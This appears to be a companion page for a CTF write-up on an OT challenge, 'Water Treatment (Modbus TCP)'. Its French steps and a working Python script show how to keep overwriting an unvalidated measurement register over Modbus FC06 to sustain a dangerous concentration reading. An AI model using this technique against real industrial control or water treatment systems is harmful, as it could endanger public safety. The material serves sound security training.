# OT#001 — Water Treatment (Modbus TCP)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-09BEB9EE24EE7D5B`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: ot/ot001.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/ot/ot001.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Résolu. Flag récupéré et transmis à l'utilisateur pour soumission manuelle. Le vrai flag est <REDACTED_FLAG> dans cette documentation.

## Concept

Résolu. Flag récupéré et transmis à l'utilisateur pour soumission manuelle. Le vrai flag est <REDACTED_FLAG> dans cette documentation.

## Objective

Reproduce the documented solution for OT#001 — Water Treatment (Modbus TCP) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation

## Tools

netcat, python, radare2

## Phases

### exploitation: Exploitation

1. r0 (setpoint) est plafonné à 200 → impossible d'atteindre une concentration dangereuse par la voie « légitime ». 2. Le contrôle de plage n'est pas appliqué à r1 (la mesure). On force donc directement la concentration mesurée : FC06 write r1 = 11100. 3. r1 décroît vers r0 → on réécrit r1=11100 en boucle pour rendre le danger *soutenu*. 4. Après ~8 s de danger soutenu, le flag est écrit en ASCII (2 car./registre 16 bits) à partir du registre 100 (0x64).

```python
import socket, struct, time
s = socket.create_connection(("", 6000), timeout=6); tid = 0
def call(pdu):
    global tid; tid += 1
    s.sendall(struct.pack(">HHHB", tid, 0, len(pdu)+1, 1) + pdu)
    return s.recv(4096)
def w6(a, v): return call(struct.pack(">BHH", 6, a, v))
def rd(a, q):
    d = call(struct.pack(">BHH", 3, a, q)); bc = d[8]; data = d[9:9+bc]
    return [struct.unpack(">H", data[i:i+2])[0] for i in range(0, len(data)-1, 2)]

for _ in range(300):
    w6(1, 11100); time.sleep(0.4)
    r = rd(100, 24)
    if any(r):
        print(b"".join(struct.pack(">H", x) for x in r).split(b"\x00")[0])
        break
```

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `ot/ot001.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/ot/ot001.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
